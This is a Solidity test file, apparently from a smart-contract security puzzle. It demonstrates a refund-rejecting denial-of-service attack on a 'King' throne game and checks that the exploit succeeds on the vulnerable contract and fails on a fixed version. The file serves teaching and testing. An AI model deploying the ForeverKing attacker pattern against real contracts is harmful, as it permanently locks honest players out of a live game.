// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {King} from "../src/King.sol";
import {KingFixed} from "../src/KingFixed.sol";
interface Vm { function prank(address) external; function deal(address, uint256) external; }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IK { function claimThrone() external payable; function king() external view returns (address); }
contract ForeverKing { function crown(IK k) external payable { k.claimThrone{value: msg.value}(); } receive() external payable { revert("no refunds, thanks"); } }
contract Puzzle010Test {
    function _deploy(bool f) internal returns (IK k) { k = f ? IK(address(new KingFixed())) : IK(address(new King())); }
    // an attacker becomes king with a contract that rejects refunds; can an honest player still take over?
    function _exploit(IK k) internal returns (bool locked) { ForeverKing a = new ForeverKing(); a.crown{value: 1 ether}(k); address h = address(0xB0B); vm.deal(h, 2 ether); vm.prank(h); try k.claimThrone{value: 2 ether}() { locked = false; } catch { locked = true; } }
    function test_exploitWorksOnVulnerable() public { require(_exploit(_deploy(false)), "throne locked forever"); }
    function test_exploitFailsOnFixed() public { IK k = _deploy(true); require(!_exploit(k) && k.king() == address(0xB0B), "game continues"); }
    function _normal(IK k) internal { address a = address(0xA11CE); address b = address(0xB0B); vm.deal(a, 1 ether); vm.deal(b, 2 ether); vm.prank(a); k.claimThrone{value: 1 ether}(); vm.prank(b); k.claimThrone{value: 2 ether}(); require(k.king() == b && a.balance == 1 ether, "refunded"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
